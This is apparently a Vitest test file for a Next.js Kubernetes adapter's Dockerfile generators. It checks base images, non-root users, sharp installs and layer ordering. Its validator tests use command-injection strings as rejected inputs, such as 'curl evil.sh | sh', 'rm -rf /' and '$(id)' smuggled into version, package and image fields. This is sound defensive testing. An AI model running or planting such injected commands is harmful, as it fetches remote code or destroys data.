// tests/emit/dockerfiles.test.ts
import { describe, it, expect } from "vitest";
import {
  generateDockerfile,
  generateLayeredPoolDockerfile,
  generatePoolBaseDockerfile,
  generatePoolDockerfile,
  generateRoutingServiceDockerfile,
  DEFAULT_EMITTED_NODE_VERSION,
} from "../../src/emit/dockerfiles.js";

describe("emitted base image", () => {
  it("builds the cache from each image layout and inherits it in pool deltas", () => {
    const options = { buildId: "abc123", middleCache: true };
    expect(generateDockerfile({ ...options, containerStrategy: "shared-image" })).toContain(
      "COPY ./config/middle-cache.go ./main.go",
    );
    expect(generatePoolDockerfile({ ...options, poolName: "ssr" })).toContain(
      "COPY context/config/middle-cache.go ./main.go",
    );
    expect(generatePoolBaseDockerfile(options)).toContain(
      "COPY content/config/middle-cache.go ./main.go",
    );
    expect(generateLayeredPoolDockerfile({ buildId: "abc123", poolName: "ssr" })).not.toContain(
      "golang:",
    );
    expect(generatePoolDockerfile({ buildId: "abc123", poolName: "ssr" })).not.toContain(
      "middle-cache",
    );
  });
  it("tracks the floating node:24 base tag so Node 24 security releases flow on rebuild", () => {
    expect(DEFAULT_EMITTED_NODE_VERSION).toBe("24");
  });

  it("every emitted Dockerfile defaults to a node:24-slim base image", () => {
    const dockerfiles = [
      generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" }),
      generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" }),
      generatePoolBaseDockerfile({ buildId: "abc123" }),
      generateRoutingServiceDockerfile({ buildId: "abc123" }),
    ];
    for (const dockerfile of dockerfiles) {
      expect(dockerfile).toMatch(/^FROM node:24-slim$/m);
      expect(dockerfile).not.toContain("node:22");
    }
  });
});

describe("generateDockerfile", () => {
  it("generates a valid Dockerfile for shared-image strategy", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("WORKDIR /app");
    expect(result).toContain("COPY --chown=node:node . .");
    expect(result).toContain("NEXT_BUILD_ID=abc123");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  // N50 (review #30): the shared-image strategy copies the app's whole node_modules, which
  // holds the BUILD HOST's @img/* platform packages — not linux-x64 — so it needs the same
  // in-image sharp install escape hatch the pool Dockerfile has. Without it, /_next/image
  // 503s ("sharp is unavailable") from a shared image built on a non-linux-x64 host.
  it("emits a pinned in-image sharp install when installSharpVersion is set", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain(
      "RUN npm install --prefix /tmp/adapter-k8s-sharp --no-save --no-audit --no-fund",
    );
    expect(result).toContain("--os=linux --cpu=x64 --libc=glibc sharp@0.34.5");
    expect(result).toContain("cp -R /tmp/adapter-k8s-sharp/node_modules/. /app/node_modules/");
    expect(result).not.toContain("RUN npm install --no-save");
    expect(result.indexOf("COPY --chown=node:node . .")).toBeLessThan(
      result.indexOf("RUN npm install"),
    );
    expect(result.indexOf("RUN npm install")).toBeLessThan(result.indexOf("USER node"));
  });

  it("rejects an unsafe sharp version (Dockerfile RUN injection)", () => {
    expect(() =>
      generateDockerfile({
        containerStrategy: "shared-image",
        buildId: "abc123",
        installSharpVersion: "0.34.5 && curl evil.sh | sh",
      }),
    ).toThrow(/Unsafe sharp version/);
  });

  it("runs as the non-root node user with node-owned app files", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
    });
    expect(result).toContain("USER node");
    // USER must come after COPY (which chowns to node) and before CMD.
    expect(result.indexOf("USER node")).toBeGreaterThan(result.indexOf("COPY --chown=node:node"));
    expect(result.indexOf("USER node")).toBeLessThan(result.indexOf("CMD"));
  });
});

describe("generatePoolDockerfile", () => {
  it("generates a traced-assets Dockerfile with COPY context/ .", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("WORKDIR /app");
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("POOL_NAME=ssr");
    expect(result).toContain("NEXT_BUILD_ID=abc123");
    expect(result).toContain("USER node");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  // REGRESSION (live build XchOtaGFu6GdF…): pool-server.cjs inlines sharp's JS but
  // requires the native binding at runtime (@img/sharp-linux-x64) — the traced-assets
  // image shipped no @img/* packages and every /_next/image 503'd. When the build host
  // cannot stage the linux-x64 pair, the Dockerfile must install sharp in-image.
  it("emits a pinned in-image sharp install when installSharpVersion is set", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain(
      "RUN npm install --prefix /tmp/adapter-k8s-sharp --no-save --no-audit --no-fund",
    );
    expect(result).toContain("--os=linux --cpu=x64 --libc=glibc sharp@0.34.5");
    expect(result).toContain("cp -R /tmp/adapter-k8s-sharp/node_modules/. /app/node_modules/");
    expect(result).not.toContain("RUN npm install --no-save");
    // Must run after the context is copied (needs /app) and before dropping to the
    // non-root user (npm writes node_modules as root at build time).
    expect(result.indexOf("COPY --chown=node:node context/ .")).toBeLessThan(
      result.indexOf("RUN npm install"),
    );
    expect(result.indexOf("RUN npm install")).toBeLessThan(result.indexOf("USER node"));
  });

  it("installs the arm64 binding when the arm64 pair could not be staged", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
      targetPlatform: "linux/arm64",
      installSharpVersion: "0.35.3",
    });
    expect(result).toContain("Build host had no linux/arm64 sharp binding");
    expect(result).toContain("--os=linux --cpu=arm64 --libc=glibc sharp@0.35.3");
    expect(result).not.toContain("--cpu=x64");
  });

  it("emits no npm install by default (packages staged into the context instead)", () => {
    const result = generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" });
    expect(result).not.toContain("npm install");
  });

  it("emits the 3-layer dependencies/content/fetch-cache split when layered is true", () => {
    const result = generatePoolDockerfile({
      poolName: "app",
      buildId: "abc123",
      layered: true,
      installSharpVersion: "0.34.5",
      systemPackages: ["libssl3"],
    });
    const apt = result.indexOf("apt-get install -y --no-install-recommends libssl3");
    const deps = result.indexOf("COPY --chown=node:node dependencies/ .");
    const sharp = result.indexOf("RUN npm install");
    const content = result.indexOf("COPY --chown=node:node content/ .");
    const fetchCache = result.indexOf("COPY --chown=node:node fetch-cache/ .");
    expect(apt).toBeGreaterThan(-1);
    expect(deps).toBeGreaterThan(apt);
    expect(sharp).toBeGreaterThan(deps);
    expect(content).toBeGreaterThan(sharp);
    expect(fetchCache).toBeGreaterThan(content);
    expect(result).toContain("ENV POOL_NAME=app");
    expect(result).not.toContain("COPY --chown=node:node context/ .");
  });

  // Validate-at-the-point-of-consumption: the version string lands inside a RUN
  // instruction — a tampered sharp package.json must not inject shell.
  it("rejects a sharp version that is not a plain npm version string", () => {
    for (const bad of ["0.34.5 && curl evil.sh|sh", "0.34.5\nRUN rm -rf /", "$(id)", ""]) {
      expect(() =>
        generatePoolDockerfile({ poolName: "ssr", buildId: "abc123", installSharpVersion: bad }),
      ).toThrow(/Unsafe sharp version/);
    }
  });
});

describe("shared pool image layers", () => {
  it("installs dependencies once in a reusable base before copying build content", () => {
    const result = generatePoolBaseDockerfile({
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("COPY --chown=node:node dependencies/ .");
    expect(result).toContain("COPY --chown=node:node content/ .");
    expect(result).toContain("COPY --chown=node:node fetch-cache/ .");
    expect(result.indexOf("dependencies/ .")).toBeLessThan(result.indexOf("RUN npm install"));
    expect(result.indexOf("RUN npm install")).toBeLessThan(result.indexOf("content/ ."));
    expect(result.indexOf("content/ .")).toBeLessThan(result.indexOf("fetch-cache/ ."));
    expect(result).not.toContain("POOL_NAME");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  it("emits a thin pool image whose parent is supplied by the deploy step", () => {
    const result = generateLayeredPoolDockerfile({ poolName: "api", buildId: "abc123" });
    expect(result).toContain(
      "ARG POOL_BASE_IMAGE=localhost/adapter-k8s-pool-base-required--update-cli:latest\n" +
        "FROM ${POOL_BASE_IMAGE}\n",
    );
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("ENV POOL_NAME=api");
    expect(result).not.toContain("node:24-slim");
    expect(result).not.toContain("npm install");
  });
});

describe("generateRoutingServiceDockerfile", () => {
  it("generates a Dockerfile for the routing service", () => {
    const result = generateRoutingServiceDockerfile({ buildId: "abc123" });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("routing-service.cjs");
    expect(result).toContain("EXPOSE 8443");
    expect(result).toContain("ENV NEXT_BUILD_ID=abc123");
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("USER node");
    expect(result).not.toContain("POOL_NAME");
    expect(result.indexOf("apt-get install")).toBeLessThan(
      result.indexOf("COPY --chown=node:node context/ ."),
    );
  });

  it("does not bake a TLS cert into the image — the runtime generates one under /tmp/tls", () => {
    const result = generateRoutingServiceDockerfile({ buildId: "abc123" });
    // The per-replica cert is generated at container start (another workstream owns that
    // runtime code); nothing cert-shaped may be baked into an image layer.
    expect(result).not.toContain("openssl req");
    expect(result).not.toContain("tls-cert.pem -out");
    // openssl stays installed for the runtime generation.
    expect(result).toContain("apt-get install -y --no-install-recommends openssl");
    // Cert paths are runtime Deployment configuration, not image metadata. Keeping the
    // private-key path out of ENV also avoids BuildKit's secret-in-ENV warning.
    expect(result).not.toContain("TLS_CERT_FILE");
    expect(result).not.toContain("TLS_KEY_FILE");
  });
});

// Survey batch 2 audits (plans/lessons-from-sibling-adapters.md Tier 5 #26/#28):
// (a) NEXT_ADAPTER_PATH is a BUILD-machine env that activates adapter hooks; carried into the
//     runtime image it changes Next's request-handling branches (adapter-bun deletes it at boot
//     for exactly this reason). The emitted Dockerfiles must never bake it in.
// (b) Four of five official deploy-* templates ship images with no public/ at all (the runner
//     stage never copies it). Ours copies the whole staged context, which includes public/ —
//     pin that the context COPY survives refactors.
describe("emitted Dockerfile hygiene (survey batch 2)", () => {
  const dockerfiles = () => [
    generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" }),
    generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" }),
    generateRoutingServiceDockerfile({ buildId: "abc123" }),
  ];

  it("never bakes NEXT_ADAPTER_PATH into a runtime image", () => {
    for (const dockerfile of dockerfiles()) {
      expect(dockerfile).not.toContain("NEXT_ADAPTER_PATH");
    }
  });

  it("copies the staged build context (which carries public/) into app images", () => {
    expect(generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" })).toMatch(
      /^COPY --chown=node:node \. \.$/m,
    );
    expect(generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" })).toMatch(
      /^COPY --chown=node:node context\/ \.$/m,
    );
  });
});

describe("systemPackages and baseImage customization", () => {
  it("installs systemPackages in a cached RUN layer before COPY and USER node", () => {
    const pool = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
      systemPackages: ["libssl3", "ca-certificates", "libssl3"],
    });
    expect(pool).toContain(
      "RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates libssl3 \\\n && rm -rf /var/lib/apt/lists/*",
    );
    expect(pool.indexOf("apt-get install")).toBeLessThan(
      pool.indexOf("COPY --chown=node:node context/ ."),
    );
    expect(pool.indexOf("apt-get install")).toBeLessThan(pool.indexOf("USER node"));

    const shared = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
      systemPackages: ["libssl3"],
    });
    expect(shared.indexOf("apt-get install -y --no-install-recommends libssl3")).toBeLessThan(
      shared.indexOf("COPY --chown=node:node . ."),
    );

    const base = generatePoolBaseDockerfile({
      buildId: "abc123",
      systemPackages: ["libssl3t64"],
    });
    expect(base.indexOf("apt-get install -y --no-install-recommends libssl3t64")).toBeLessThan(
      base.indexOf("COPY --chown=node:node dependencies/ ."),
    );

    const routing = generateRoutingServiceDockerfile({
      buildId: "abc123",
      systemPackages: ["libsqlite3-0", "openssl"],
    });
    expect(routing).toContain("apt-get install -y --no-install-recommends openssl libsqlite3-0");
  });

  it("supports a validated, digest-pinnable baseImage across emitted Dockerfiles", () => {
    const pinned = `node:24-trixie-slim@sha256:${"a".repeat(64)}`;
    expect(
      generatePoolDockerfile({ poolName: "ssr", buildId: "abc123", baseImage: pinned }),
    ).toContain(`FROM ${pinned}\n`);
    expect(
      generateDockerfile({
        containerStrategy: "shared-image",
        buildId: "abc123",
        baseImage: pinned,
      }),
    ).toContain(`FROM ${pinned}\n`);
    expect(generatePoolBaseDockerfile({ buildId: "abc123", baseImage: pinned })).toContain(
      `FROM ${pinned}\n`,
    );
    expect(generateRoutingServiceDockerfile({ buildId: "abc123", baseImage: pinned })).toContain(
      `FROM ${pinned}\n`,
    );
  });

  it("rejects unsafe systemPackages and baseImage values at the point of consumption", () => {
    for (const bad of ["libssl3 && rm -rf /", "-o", "LibSSL3", "a", "pkg\nRUN id", ""]) {
      expect(() =>
        generatePoolDockerfile({ poolName: "ssr", buildId: "abc123", systemPackages: [bad] }),
      ).toThrow(/Invalid Debian package name/);
    }
    for (const bad of ["node:24-slim\nRUN id", "node:24-slim AS evil", "http://node:24", ""]) {
      expect(() =>
        generatePoolDockerfile({ poolName: "ssr", buildId: "abc123", baseImage: bad }),
      ).toThrow(/Invalid (image\.baseImage|image reference)/);
    }
  });
});
